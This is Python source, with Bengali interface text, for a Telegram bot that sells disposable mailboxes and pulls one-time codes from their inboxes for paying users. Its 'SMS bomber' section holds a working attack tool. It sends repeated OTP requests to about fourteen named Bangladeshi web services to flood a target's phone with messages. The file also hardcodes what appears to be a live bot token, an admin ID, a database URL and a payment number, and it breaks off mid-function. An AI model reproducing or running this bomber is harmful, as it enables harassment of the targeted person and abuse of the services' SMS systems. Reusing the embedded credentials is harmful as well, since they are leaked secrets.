import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton, BotCommand, ReplyKeyboardMarkup, KeyboardButton
import requests
import time
import smtplib
import json
import re
import threading
import string
import random
import email
from email import policy
from datetime import datetime

TOKEN = '8669574377:AAHWV_XnSPL6jMtnv_QGYFZyjbyzLu4fvnA'
ADMIN_CHAT_ID = "8789987504"
bot = telebot.TeleBot(TOKEN)

FIREBASE_URL = "https://cyberflux-69ccd-default-rtdb.firebaseio.com"

# ---------------- ৫ টি নির্দিষ্ট Mail APIs ----------------

MAIL_APIS = {
    "1": {"name": "Mail.tm",         "price": 0.0, "type": "gw_tm",    "base_url": "https://api.mail.tm"},
    "2": {"name": "Mail.gw",         "price": 0.3, "type": "gw_tm",    "base_url": "https://api.mail.gw"}
}

MAX_POOL_PER_API = 100

try:
    bot.delete_my_commands()
    bot.set_my_commands([
        BotCommand("start",   "বট রিস্টার্ট করুন 🔄"),
        BotCommand("sendsms", "SMS পাঠানো শুরু করুন 📩"),
        BotCommand("policy",  "বটের পলিসি দেখুন 📜"),
        BotCommand("info",    "বটের ইনফো দেখুন ℹ️")
    ])
except Exception as e:
    print(f"❌ কমান্ড মেনু সেট করতে সমস্যা হয়েছে: {e}")

user_data = {}
email_data = {}
seen_otps_global = {}
bombing_status = {}  

# ---------------- ফায়ারবেস হেল্পার ফাংশন ----------------

def get_db(path):
    try:
        res = requests.get(f"{FIREBASE_URL}/{path}.json", timeout=10)
        return res.json() if res.status_code == 200 else None
    except:
        return None

def set_db(path, data):
    try:
        requests.put(f"{FIREBASE_URL}/{path}.json", json=data, timeout=10)
    except:
        pass

def push_db(path, data):
    try:
        res = requests.post(f"{FIREBASE_URL}/{path}.json", json=data, timeout=10)
        return res.json().get("name")
    except:
        return None

def delete_db(path):
    try:
        requests.delete(f"{FIREBASE_URL}/{path}.json", timeout=10)
    except:
        pass

def sanitize_key(key):
    return re.sub(r'[.#$\[\]/]', '', key)

# ---------------- একটি API থেকে মেইল তৈরির চেষ্টা ----------------

def try_create_email(api_id):
    api_info = MAIL_APIS.get(str(api_id))
    if not api_info:
        return None

    api_type = api_info.get("type", "standard")  

    if api_type == "1secmail":
        try:
            res = requests.get("https://www.1secmail.com/api/v1/?action=genRandomMailbox&count=1", timeout=10)
            if res.status_code == 200:
                email_addr = res.json()[0]
                return {"email": email_addr, "token": email_addr}
            return None
        except Exception as e:
            print(f"1secmail error: {e}")
            return None

    elif api_type == "developermail":
        try:
            res = requests.put("https://www.developermail.com/api/v1/mailbox", timeout=10)
            if res.status_code == 200:
                data = res.json().get("result", {})
                email_addr = f"{data['name']}@developermail.com"
                return {"email": email_addr, "token": data['token']}
            return None
        except Exception as e:
            print(f"developermail error: {e}")
            return None

    elif api_type == "gw_tm":  
        base_url = api_info["base_url"]  
        try:  
            res_dom = requests.get(f"{base_url}/domains", timeout=10)  
            if res_dom.status_code != 200: return None  
            
            domains_data = res_dom.json().get("hydra:member",[])  
            if not domains_data: return None  
            domain = domains_data[0].get("domain")  

            rand_str = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))  
            email_addr = f"user_{rand_str}@{domain}"  
            password = f"pass_{rand_str}"  

            res_acc = requests.post(  
                f"{base_url}/accounts",  
                json={"address": email_addr, "password": password},  
                headers={"Content-Type": "application/json"},  
                timeout=10  
            )  
            if res_acc.status_code not in [200, 201]: return None  

            res_tok = requests.post(  
                f"{base_url}/token",  
                json={"address": email_addr, "password": password},  
                headers={"Content-Type": "application/json"},  
                timeout=10  
            )  
            if res_tok.status_code != 200: return None  
            
            token = res_tok.json().get("token")  
            if email_addr and token:  
                return {"email": email_addr, "token": token}  
            return None  
        except Exception as e:  
            return None  

    return None

# ================================================================
# ---------------- রিপ্লাই কিবোর্ড মেনু ----------------
# ================================================================

MENU_OPTIONS =["📩 Send SMS", "📧 Email sent", "💰 Deposit", "💼 Balance", "🛒 Buy Mail", "📩 Get OTP", "🎁 Redeem", "🎟 Create Redeem", "🕒 History", "📜 Policy", "ℹ️ Info"]

def get_main_menu():
    markup = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    markup.row(KeyboardButton("📩 Send SMS"), KeyboardButton("📧 Email sent"))
    markup.row(KeyboardButton("💰 Deposit"), KeyboardButton("💼 Balance"))
    markup.row(KeyboardButton("🛒 Buy Mail"), KeyboardButton("📩 Get OTP"))
    markup.row(KeyboardButton("🎁 Redeem"), KeyboardButton("🎟 Create Redeem"))
    markup.row(KeyboardButton("🕒 History"), KeyboardButton("📜 Policy"))
    markup.row(KeyboardButton("ℹ️ Info"))
    return markup

@bot.message_handler(commands=['start'])
def send_welcome(message):
    bot.send_message(message.chat.id, "স্বাগতম! নিচের মেনু থেকে অপশন সিলেক্ট করুন:", reply_markup=get_main_menu())

@bot.message_handler(commands=['policy'])
@bot.message_handler(func=lambda message: message.text == "📜 Policy")
def handle_policy(message):
    bot.reply_to(message, "📜 Policy:\nএই বটটি শুধুমাত্র মজার উদ্দেশ্যে (Fun purpose) তৈরি করা হয়েছে।")

@bot.message_handler(commands=['info'])
@bot.message_handler(func=lambda message: message.text == "ℹ️ Info")
def handle_info(message):
    bot.reply_to(message, "ℹ️ Info:\n👨‍💻 Made by Fahim\n🇧🇩 Made in Bangladesh")

# ---------------- BALANCE & DEPOSIT ----------------

@bot.message_handler(func=lambda message: message.text == "💼 Balance")
def check_balance(message):
    chat_id = message.chat.id
    balance = get_db(f"users/{chat_id}/balance") or 0.0
    bot.reply_to(message, f"💼 আপনার বর্তমান ব্যালেন্স: {balance:.2f} টাকা", parse_mode="Markdown")

@bot.message_handler(func=lambda message: message.text == "💰 Deposit")
def handle_deposit(message):
    chat_id = message.chat.id
    text = ("💳 ডিপোজিট করুন\n\n"
            "নিচের বিকাশ নাম্বারে Send Money করুন। নাম্বারটিতে ক্লিক করলেই কপি হয়ে যাবে।\n\n"
            "Bkash: 01704027570\n\n"
            "টাকা পাঠানোর পর আপনার Transaction ID (TrxID) নিচে দিন:")
    msg = bot.send_message(chat_id, text, parse_mode="Markdown")
    bot.register_next_step_handler(msg, process_trx_id)

def process_trx_id(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    user_data[chat_id] = {'trx_id': message.text}
    msg = bot.send_message(chat_id, "💵 এবার Amount (টাকার পরিমাণ) লিখুন:")
    bot.register_next_step_handler(msg, process_deposit_amount)

def process_deposit_amount(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    try:
        amount = float(message.text)
        trx_id = user_data[chat_id]['trx_id']

        deposit_data = {  
            "chat_id": chat_id, "username": message.chat.username or str(chat_id),  
            "trx_id": trx_id, "amount": amount, "status": "pending", "time": time.time()  
        }  
        dep_id = push_db("deposits", deposit_data)  
        bot.send_message(chat_id, "⏳ Waiting for approval... আপনার রিকুয়েস্ট এডমিনের কাছে পাঠানো হয়েছে।")  

        markup = InlineKeyboardMarkup()  
        markup.add(  
            InlineKeyboardButton("✅ Accept", callback_data=f"dep_acc_{dep_id}_{chat_id}_{amount}"),  
            InlineKeyboardButton("❌ Reject", callback_data=f"dep_rej_{dep_id}_{chat_id}")  
        )  
        bot.send_message(ADMIN_CHAT_ID, f"🔔 **New Deposit Request!**\n\nUser: {chat_id}\nTrxID: `{trx_id}`\nAmount: {amount} Tk", reply_markup=markup, parse_mode="Markdown")  
    except ValueError:  
        bot.send_message(chat_id, "❌ Amount অবশ্যই সংখ্যায় হতে হবে।")

@bot.callback_query_handler(func=lambda call: call.data.startswith('dep_'))
def handle_deposit_action(call):
    parts = call.data.split('_')
    action, dep_id, chat_id = parts[1], parts[2], parts[3]

    if action == "acc":  
        amount = float(parts[4])  
        current_bal = get_db(f"users/{chat_id}/balance") or 0.0  
        set_db(f"users/{chat_id}/balance", current_bal + amount)  
        set_db(f"deposits/{dep_id}/status", "approved")  
        bot.edit_message_text("✅ Deposit Accepted & Balance Added.", call.message.chat.id, call.message.message_id)  
        bot.send_message(chat_id, f"🎉 **Success!** আপনার {amount} টাকা ব্যালেন্সে এড হয়েছে।", parse_mode="Markdown")  
    elif action == "rej":  
        set_db(f"deposits/{dep_id}/status", "rejected")  
        bot.edit_message_text("❌ Deposit Rejected.", call.message.chat.id, call.message.message_id)  
        bot.send_message(chat_id, "❌ আপনার ডিপোজিট রিকুয়েস্ট রিজেক্ট করা হয়েছে।")

# ================================================================
# REDEEM & CREATE REDEEM
# ================================================================

@bot.message_handler(func=lambda message: message.text == "🎟 Create Redeem")
def handle_create_redeem(message):
    msg = bot.send_message(message.chat.id, "🎟 **রিডিম কোড তৈরি করুন**\n\nআপনার কোডটির নাম বা কোড কী হবে তা লিখুন: (যেকোনো নাম, নম্বর বা সিম্বল)", parse_mode="Markdown")
    bot.register_next_step_handler(msg, process_redeem_name)

def process_redeem_name(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    
    code_name = sanitize_key(message.text.strip())
    if not code_name:
        bot.send_message(chat_id, "❌ কোডের নাম সঠিক নয়। আবার চেষ্টা করুন।")
        return
        
    user_data[chat_id] = {'redeem_code': code_name}
    msg = bot.send_message(chat_id, "💵 এই কোডটি রিডিম করলে **একজন ইউজার** কত টাকা পাবে? (Amount দিন)", parse_mode="Markdown")
    bot.register_next_step_handler(msg, process_redeem_amount)

def process_redeem_amount(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    try:
        amount = float(message.text)
        if amount <= 0: raise ValueError
        user_data[chat_id]['redeem_amount'] = amount
        msg = bot.send_message(chat_id, "👥 এই কোডটি সর্বোচ্চ **কতজন ইউজার** ব্যবহার করতে পারবে? (সংখ্যা দিন)", parse_mode="Markdown")
        bot.register_next_step_handler(msg, process_redeem_users)
    except ValueError:
        bot.send_message(chat_id, "❌ Amount অবশ্যই একটি সঠিক সংখ্যা হতে হবে।")

def process_redeem_users(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    try:
        max_users = int(message.text)
        if max_users <= 0: raise ValueError

        code_name = user_data[chat_id]['redeem_code']
        amount = user_data[chat_id]['redeem_amount']
        total_cost = amount * max_users

        balance = get_db(f"users/{chat_id}/balance") or 0.0
        if balance < total_cost:
            bot.send_message(chat_id, f"❌ আপনার পর্যাপ্ত ব্যালেন্স নেই!\nএই কোডটি বানাতে মোট {total_cost} টাকা লাগবে।", parse_mode="Markdown")
            return

        existing_code = get_db(f"redeem_codes/{code_name}")
        if existing_code:
            bot.send_message(chat_id, "❌ এই নামের কোডটি ইতিমধ্যে ডাটাবেসে রয়েছে। অন্য কোনো নাম ব্যবহার করুন।")
            return

        set_db(f"users/{chat_id}/balance", balance - total_cost)
        
        code_data = {
            "creator": chat_id,
            "amount": amount,
            "max_uses": max_users,
            "used_count": 0,
            "used_by": {"dummy": True}
        }
        set_db(f"redeem_codes/{code_name}", code_data)

        success_text = (
            f"✅ **Your Redeem Code Created Successfully!**\n\n"
            f"🎟 *Code:* `{code_name}`\n"
            f"💵 *Amount (Per User):* {amount} ৳\n"
            f"👥 *Total Users:* {max_users}\n"
            f"💰 *Cost Deducted:* {total_cost} ৳\n\n"
            f"💡 *উপরের কোডটিতে ক্লিক করলেই কপি হয়ে যাবে। এটি আপনার ফ্রেন্ডদের দিন।*")
        bot.send_message(chat_id, success_text, parse_mode="Markdown")

    except ValueError:
        bot.send_message(chat_id, "❌ ইউজারের সংখ্যা অবশ্যই একটি সঠিক পূর্ণসংখ্যা হতে হবে।")

@bot.message_handler(func=lambda message: message.text == "🎁 Redeem")
def handle_redeem(message):
    msg = bot.send_message(message.chat.id, "🎁 আপনার কাছে থাকা **Redeem Code** টি নিচে দিন:", parse_mode="Markdown")
    bot.register_next_step_handler(msg, process_redeem_code)

def process_redeem_code(message):
    chat_id = message.chat.id
    if message.text in MENU_OPTIONS: return
    
    code = sanitize_key(message.text.strip())

    code_data = get_db(f"redeem_codes/{code}")
    if not code_data:
        bot.send_message(chat_id, "❌ ইনভ্যালিড রিডিম কোড! কোডটি ভুল বা অস্তিত্বহীন।")
        return

    max_uses = code_data.get('max_uses', 0)
    used_count = code_data.get('used_count', 0)
    used_by = code_data.get('used_by', {})

    if str(chat_id) in used_by:
        bot.send_message(chat_id, "❌ আপনি ইতিমধ্যে এই কোডটি ব্যবহার করেছেন! একটি কোড একবারই ব্যবহার করা যায়।")
        return

    if used_count >= max_uses:
        bot.send_message(chat_id, "❌ দুঃখিত! এই কোডটির লিমিট শেষ (Expired)।")
        return

    amount = float(code_data.get('amount', 0))
    balance = get_db(f"users/{chat_id}/balance") or 0.0
    set_db(f"users/{chat_id}/balance", balance + amount)

    set_db(f"redeem_codes/{code}/used_count", used_count + 1)
    set_db(f"redeem_codes/{code}/used_by/{chat_id}", True)

    bot.send_message(chat_id, f"🎉 **Congratulations!**\nআপনি সফলভাবে রিডিম করেছেন এবং **{amount} ৳** পেয়েছেন।\n💼 বর্তমান ব্যালেন্স: {balance + amount} ৳", parse_mode="Markdown")

# ================================================================
# BUY MAIL
# ================================================================

@bot.message_handler(func=lambda message: message.text == "🛒 Buy Mail")
def handle_buy_mail(message):
    chat_id = message.chat.id
    markup = InlineKeyboardMarkup(row_width=2)
    buttons = [InlineKeyboardButton(f"{info['name']} ({info['price']}৳) ⚡", callback_data=f"buymail_{api_id}") for api_id, info in MAIL_APIS.items()]
    markup.add(*buttons)
    bot.send_message(chat_id, "📢 মেইল কিনুন\n\n⚡ = সরাসরি লাইভ তৈরি হবে\n\nসিলেক্ট করুন:", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith('buymail_'))
def process_buy_mail(call):
    chat_id = call.message.chat.id
    api_id = call.data.split('_')[1]

    api_info = MAIL_APIS.get(api_id)  
    if not api_info: return  

    price = float(api_info['price'])  
    balance = get_db(f"users/{chat_id}/balance") or 0.0  

    if balance < price:  
        bot.answer_callback_query(call.id, "❌ আপনার পর্যাপ্ত ব্যালেন্স নেই!", show_alert=True)  
        return  

    bot.send_message(chat_id, f"⏳ {api_info['name']} মেইল তৈরি করা হচ্ছে, অপেক্ষা করুন...")  
    result = try_create_email(api_id)  

    if result:  
        email_addr = result["email"]  
        token = result["token"]  

        set_db(f"users/{chat_id}/balance", balance - price)  
        push_db(f"users/{chat_id}/history", {  
            "email": email_addr, "token": token, "api_id": api_id,  
            "time": time.strftime("%Y-%m-%d %H:%M:%S"), "source": "live"  
        })  

        text = (f"✅ *Email Created Successfully!*\n\n📧 Email: `{email_addr}`\n🔑 Token: `{token}`\n\n"
                f"💡 '📩 Get OTP' তে গিয়ে Token বা Email দিয়ে OTP দেখুন।\n💸 {price} টাকা কাটা হয়েছে।")  
        bot.send_message(chat_id, text, parse_mode="Markdown")  
    else:  
        bot.send_message(chat_id, f"❌ *{api_info['name']} এখন সাময়িক অনুপলব্ধ।*\n\n💡 কিছুক্ষণ পর আবার চেষ্টা করুন। টাকা কাটা হয়নি।", parse_mode="Markdown")

# ================================================================
# 🔥 FULL RAW EMAIL GET OTP (Crash Free)
# ================================================================

# ================================================================
# BUY MAIL
# ================================================================

# ... (Buy Mail এর কোডগুলো যেমন ছিল তেমনই থাকবে) ...

# ================================================================
# GET OTP (Fixed: One Latest OTP & Template Mode)
# ================================================================

@bot.message_handler(func=lambda message: message.text == "📩 Get OTP")
def handle_get_otp(message):
    msg = bot.send_message(message.chat.id, "🔑 অনুগ্রহ করে আপনার মেইলের Token বা Email টি দিন:")
    bot.register_next_step_handler(msg, process_check_inbox)

def process_check_inbox(message):
    chat_id = message.chat.id
    input_val = (message.text or "").strip()

    if input_val in MENU_OPTIONS: return  

    history = get_db(f"users/{chat_id}/history") or {}  
    history_items =[(str(i), v) for i, v in enumerate(history) if v] if isinstance(history, list) else list(history.items()) if isinstance(history, dict) else[]  

    target_email, target_api_id, actual_token = None, None, None  
    for _, v in history_items:  
        if not isinstance(v, dict): continue  
        if v.get("token") == input_val or v.get("email") == input_val:  
            target_email = v.get("email")  
            target_api_id = str(v.get("api_id", "1"))  
            actual_token = v.get("token")  
            break  

    if not target_email:  
        bot.send_message(chat_id, "❌ এই টোকেন বা ইমেইলটি আপনার হিস্ট্রিতে পাওয়া যায়নি।")  
        return  

    api_info = MAIL_APIS.get(target_api_id, MAIL_APIS["1"])  
    api_type = api_info.get("type", "standard")  

    bot.send_message(chat_id, "⏳ ইনবক্স চেক করা হচ্ছে...")  

    try:  
        if api_type == "1secmail":
            login, domain = target_email.split('@')
            res = requests.get(f"https://www.1secmail.com/api/v1/?action=getMessages&login={login}&domain={domain}", timeout=15)
            if res.status_code != 200:
                bot.send_message(chat_id, "📭 সার্ভার সমস্যা। কিছুক্ষণ পর চেষ্টা করুন।")
                return
            
            raw_messages = res.json()
            if isinstance(raw_messages, dict): raw_messages = [raw_messages] 
            if not isinstance(raw_messages, list) or not raw_messages:
                bot.send_message(chat_id, "📭 ইনবক্স খালি। এখনো কোনো ওটিপি আসেনি।")
                return
                
            if actual_token not in seen_otps_global: seen_otps_global[actual_token] = set()

            # শুধু নতুন (আনসিন) মেসেজগুলো ফিল্টার করা
            unseen_ids =[]
            for msg_meta in raw_messages:
                if not isinstance(msg_meta, dict): continue
                msg_id = str(msg_meta.get("id"))
                if msg_id and msg_id not in seen_otps_global[actual_token]:
                    unseen_ids.append(msg_id)

            if not unseen_ids:
                bot.send_message(chat_id, "📭 নতুন কোনো ওটিপি আসেনি।")
                return

            # জমানো সবগুলো মেইল Seen করে দেওয়া হবে, কিন্তু পাঠানো হবে শুধু সর্বশেষ ১টি
            for mid in unseen_ids:
                seen_otps_global[actual_token].add(mid)

            latest_msg_id = unseen_ids[0]
            
            full_res = requests.get(f"https://www.1secmail.com/api/v1/?action=readMessage&login={login}&domain={domain}&id={latest_msg_id}", timeout=10)
            if full_res.status_code == 200:
                full_msg = full_res.json()
                if isinstance(full_msg, list) and len(full_msg) > 0: full_msg = full_msg[0]
                
                subject = full_msg.get("subject", "")
                body = full_msg.get("textBody", "")
                service = full_msg.get("from", "Unknown")
                date = full_msg.get("date", "Just Now")
                
                otp_match = re.search(r"\b\d{4,8}\b", subject + " " + body)
                code = otp_match.group(0) if otp_match else "No Code Found"
                
                bot.send_message(chat_id, f"🏢 Service : {service}\n🔢 Code : {code}\n🕒 Time : {date}")

        elif api_type == "developermail":
            name = target_email.split('@')[0]
            headers = {"X-MailboxToken": actual_token, "Accept": "application/json"}
            res = requests.get(f"https://www.developermail.com/api/v1/mailbox/{name}", headers=headers, timeout=15)
            raw_res = res.json()
            
            if isinstance(raw_res, dict): msg_ids = raw_res.get("result",[])
            elif isinstance(raw_res, list): msg_ids = raw_res
            else: msg_ids =[]
            
            if not msg_ids:
                bot.send_message(chat_id, "📭 ইনবক্স খালি। এখনো কোনো ওটিপি আসেনি।")
                return
                
            if actual_token not in seen_otps_global: seen_otps_global[actual_token] = set()
            
            unseen_ids =[m for m in msg_ids if m not in seen_otps_global[actual_token]]
            if not unseen_ids:
                bot.send_message(chat_id, "📭 নতুন কোনো ওটিপি আসেনি।")
                return

            for mid in unseen_ids:
                seen_otps_global[actual_token].add(mid)

            latest_msg_id = unseen_ids[0]
                
            m_res = requests.get(f"https://www.developermail.com/api/v1/mailbox/{name}/messages/{latest_msg_id}", headers=headers, timeout=10)
            if m_res.status_code == 200:
                m_data = m_res.json()
                raw_msg = m_data.get("result", "") if isinstance(m_data, dict) else str(m_data)
                msg_obj = email.message_from_string(raw_msg, policy=policy.default)
                
                body_part = msg_obj.get_body(preferencelist=('plain', 'html'))
                body = body_part.get_content() if body_part else ""
                subject = str(msg_obj.get('subject', ''))
                service = str(msg_obj.get('from', 'Unknown'))
                
                otp_match = re.search(r"\b\d{4,8}\b", subject + " " + body)
                code = otp_match.group(0) if otp_match else "No Code Found"
                
                bot.send_message(chat_id, f"🏢 Service : {service}\n🔢 Code : {code}\n🕒 Time : Just Now")

        elif api_type == "gw_tm":
            base_url = api_info["base_url"]  
            headers = {"Authorization": f"Bearer {actual_token}", "Accept": "application/json"}
            res = requests.get(f"{base_url}/messages", headers=headers, timeout=15)
            
            if res.status_code != 200:
                bot.send_message(chat_id, "📭 ইনবক্সে কোনো মেসেজ নেই বা মেয়াদ শেষ।")
                return
            
            raw_data = res.json()
            if isinstance(raw_data, dict):
                raw_messages = raw_data.get("hydra:member", raw_data.get("messages",[]))
            elif isinstance(raw_data, list):
                raw_messages = raw_data
            else:
                raw_messages =[]

            if not raw_messages:
                bot.send_message(chat_id, "📭 ইনবক্স খালি।")
                return
                
            if actual_token not in seen_otps_global: seen_otps_global[actual_token] = set()
            
            unseen_msgs =[]
            for msg in raw_messages:
                if not isinstance(msg, dict): continue
                msg_id = msg.get("id") or msg.get("@id")
                if msg_id and str(msg_id) not in seen_otps_global[actual_token]:
                    unseen_msgs.append((str(msg_id), msg))
                    
            if not unseen_msgs:
                bot.send_message(chat_id, "📭 নতুন কোনো ওটিপি আসেনি।")
                return

            for mid, _ in unseen_msgs:
                seen_otps_global[actual_token].add(mid)
                
            latest_msg_id, latest_msg_meta = unseen_msgs[0]
                
            m_res = requests.get(f"{base_url}/messages/{latest_msg_id}", headers=headers, timeout=10)
            if m_res.status_code == 200:
                full_m = m_res.json()
                if isinstance(full_m, dict):
                    subject = str(full_m.get("subject", ""))
                    body = str(full_m.get("text", ""))
                    
                    from_data = latest_msg_meta.get("from", "Unknown")
                    service = from_data.get("address", "Unknown") if isinstance(from_data, dict) else str(from_data)
                    date = latest_msg_meta.get("createdAt", "Just Now")
                    
                    otp_match = re.search(r"\b\d{4,8}\b", subject + " " + body)
                    code = otp_match.group(0) if otp_match else "No Code Found"
                    
                    bot.send_message(chat_id, f"🏢 Service : {service}\n🔢 Code : {code}\n🕒 Time : {date}")

    except Exception as e:  
        bot.send_message(chat_id, f"❌ ইনবক্স লোড করতে সমস্যা হয়েছে।\nDebug: `{str(e)}`")

# ---------------- HISTORY ----------------

@bot.message_handler(func=lambda message: message.text == "🕒 History")
def handle_history(message):
    chat_id = message.chat.id
# ... (হিস্ট্রি অপশনের বাকি কোড যেমন ছিল তেমনই থাকবে)
    history = get_db(f"users/{chat_id}/history") or {}

    if isinstance(history, list):  
        history_items =[(str(i), v) for i, v in enumerate(history) if v]  
    elif isinstance(history, dict):  
        history_items = list(history.items())  
    else:  
        history_items =[]  

    history_items = history_items[-10:]

    if not history_items:  
        bot.send_message(chat_id, "📭 আপনার কোনো হিস্ট্রি নেই।")  
        return  

    text = "🕒 **Your Recent Mail History:**\n\n"  
    for _, v in history_items:  
        if not isinstance(v, dict):  
            continue  
        email_addr = v.get("email", "—")  
        token = v.get("token", "—")  
        when = v.get("time", "—")  
        text += f"📧 `{email_addr}`\n🔑 `{token}`\n🕒 {when}\n➖➖➖➖➖➖\n"  

    try:
        bot.send_message(chat_id, text, parse_mode="Markdown")
    except Exception as e:
        bot.send_message(chat_id, "❌ হিস্ট্রি লোড করতে সমস্যা হচ্ছে।")

# ================================================================
# 🔥 SMS BOMBER
# ================================================================

def get_sms_apis(number):
    num_clean = re.sub(r'\D', '', number)
    if num_clean.startswith('880'): num_clean = num_clean[3:]
    elif num_clean.startswith('88'): num_clean = num_clean[2:]
    elif num_clean.startswith('0'): num_clean = num_clean[1:]
    
    num_0 = f"0{num_clean}"
    num_88 = f"88{num_0}"
    num_plus88 = f"+88{num_0}"

    return[
        {"name": "Bioscope", "method": "POST", "url": "https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en", "json": {"number": num_plus88}},
        {"name": "BTCL MyBTCL", "method": "POST", "url": "https://mybtcl.btcl.gov.bd/api/ecare/anonym/sendOTP.json", "json": {"phoneNbr": num_0, "email": "", "OTPType": 1, "userName": ""}},
        {"name": "BD Tickets", "method": "POST", "url": "https://api.bdtickets.com:20100/v1/auth", "json": {"createUserCheck": True, "phoneNumber": num_plus88, "applicationChannel": "WEB_APP"}},
        {"name": "Apex4U", "method": "POST", "url": "https://api.apex4u.com/api/auth/login", "json": {"phoneNumber": num_0}},
        {"name": "Swap.com.bd", "method": "POST", "url": "https://api.swap.com.bd/api/v1/send-otp/v2", "json": {"phone": num_0}},
        {"name": "Arogga", "method": "POST", "url": "https://api.arogga.com/auth/v1/sms/send/?f=web&b=Chrome", "data": {"mobile": num_0, "fcmToken": "", "referral": ""}},
        {"name": "Fundesh", "method": "POST", "url": "https://fundesh.com.bd/api/auth/generateOTP?service_key=", "json": {"msisdn": num_0}},
        {"name": "Garibook", "method": "POST", "url": "https://api.garibookadmin.com/api/v3/user/login", "json": {"mobile": num_0, "recaptcha_token": "garibookcaptcha", "channel": "web"}},
        {"name": "AppLink", "method": "POST", "url": "https://apps.applink.com.bd/appstore-v4-server/login/otp/request", "json": {"msisdn": num_88}},
        {"name": "Bikroy", "method": "GET", "url": f"https://bikroy.com/data/phone_number_login/verifications/phone_login?phone={num_0}"},
        {"name": "MyGP Cinematic", "method": "POST", "url": f"https://api.mygp.cinematic.mobi/api/v1/send-common-otp/wap/{num_plus88}", "json": {"headers": {"Content-Type": "application/json"}}},
        {"name": "Ghoori Learning", "method": "POST", "url": "https://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=web", "json": {"mobile_no": num_0}},
        {"name": "Deepto Play", "method": "POST", "url": "https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en", "json": {"number": num_plus88}},
        {"name": "GP Web", "method": "POST", "url": "https://webloginda.grameenphone.com/backend/api/v1/otp", "data": {"msisdn": num_0}}
    ]

@bot.message_handler(commands=['sendsms'])
@bot.message_handler(func=lambda message: message.text == "📩 Send SMS")
def handle_send_sms(message):
    chat_id = message.chat.id
    msg = bot.send_message(chat_id, "📱 টার্গেট নাম্বারটি লিখুন (যেমন: 017...):")
    bot.register_next_step_handler(msg, process_sms_number)

def process_sms_number(message):
    chat_id = message.chat.id
    number = (message.text or "").strip()
    
    if number in MENU_OPTIONS: return
        
    user_data[chat_id] = {'number': number}
    
    markup = InlineKeyboardMarkup()
    markup.add(InlineKeyboardButton("▶️ Start Bombing", callback_data=f"start_bomb_{chat_id}"))
    bot.send_message(chat_id, f"🎯 টার্গেট সেট করা হয়েছে: {number}\n\nবোম্বিং শুরু করতে নিচের 'Start Bombing' বাটনে ক্লিক করুন।", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith('start_bomb_'))
def start_bombing_callback(call):
    chat_id = call.message.chat.id
    if bombing_status.get(chat_id, False):
        bot.answer_callback_query(call.id, "⚠️ বোম্বিং ইতিমধ্যে চলছে!", show_alert=True)
        return
        
    number = user_data.get(chat_id, {}).get('number')
    if not number:
        bot.answer_callback_query(call.id, "❌ নাম্বার পাওয়া যায়নি। আবার 'Send SMS' সিলেক্ট করুন।", show_alert=True)
        return
        
    balance = get_db(f"users/{chat_id}/balance") or 0.0
    if balance <= 0.01:
        bot.answer_callback_query(call.id, "❌ আপনার পর্যাপ্ত ব্যালেন্স নেই!", show_alert=True)
        return

    bombing_status[chat_id] = True
    bot.answer_callback_query(call.id, "🚀 বোম্বিং শুরু হচ্ছে...")
    
    markup = InlineKeyboardMarkup()
    markup.add(InlineKeyboardButton("🛑 Stop Bombing", callback_data=f"stop_bomb_{chat_id}"))
    
    bot.edit_message_text(f"🔥 *SMS Bombing Started!*\n📱 টার্গেট: `{number}`\n⏳ মেসেজ পাঠানো শুরু হচ্ছে...", chat_id, call.message.message_id, reply_markup=markup, parse_mode="Markdown")
    
    threading.Thread(target=bomb_thread_worker, args=(chat_id, call.message.message_id, number)).start()

@bot.callback_query_handler(func=lambda call: call.data.startswith('stop_bomb_'))
def stop_bombing_callback(call):
    chat_id = call.message.chat.id
    bombing_status[chat_id] = False
    bot.answer_callback_query(call.id, "🛑 বোম্বিং স্টপ করা হচ্ছে...")
    try:
        bot.edit_message_text("🛑 **SMS বোম্বিং সফলভাবে বন্ধ করা হয়েছে।**", chat_id, call.message.message_id, parse_mode="Markdown")
    except:
        pass

def bomb_thread_worker(chat_id, message_id, number):
    apis = get_sms_apis(number)
    logs =[]
    success_count = 0
    
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept": "application/json, text/plain, */*"
    }
    
    last_update = time.time()
    
    while bombing_status.get(chat_id, False):
        for api in apis:
            if not bombing_status.get(chat_id, False):
                break
                
            try:
                if api['method'] == 'POST':
                    if 'json' in api:
                        res = requests.post(api['url'], json=api['json'], headers=headers, timeout=8)
                    else:
                        res = requests.post(api['url'], data=api.get('data'), headers=headers, timeout=8)
                else:
                    res = requests.get(api['url'], headers=headers, timeout=8)
                    
                if res.status_code in[200, 201, 202]:
                    logs.append(f"✅ SMS Sent Successfully from {api['name']}")
                    success_count += 1
                else:
                    logs.append(f"❌ SMS Failed from {api['name']}")
            except Exception:
                pass
                
            display_logs = logs[-6:] if logs else ["⏳ Sending Request..."]
            log_text = "\n".join(display_logs)
            text = f"🔥 *SMS Bombing LIVE*\n📱 Target: `{number}`\n\n*Live Sent Updates:*\n{log_text}"
            
            if time.time() - last_update > 2.0:
                markup = InlineKeyboardMarkup()
                markup.add(InlineKeyboardButton("🛑 Stop Bombing", callback_data=f"stop_bomb_{chat_id}"))
                try:
                    bot.edit_message_text(text, chat_id, message_id, reply_markup=markup, parse_mode="Markdown")
                    last_update = time.time()
                except Exception:
                    pass
                
            time.sleep(1) 
            
    cost = success_count * 0.01
    current_bal = get_db(f"users/{chat_id}/balance") or 0.0
    set_db(f"users/{chat_id}/balance", max(0.0, current_bal - cost))

# ---------------- EMAIL SENDER HANDLER ----------------

@bot.message_handler(func=lambda message: message.text == "📧 Email sent")
def handle_email_menu(message):
    markup = InlineKeyboardMarkup()
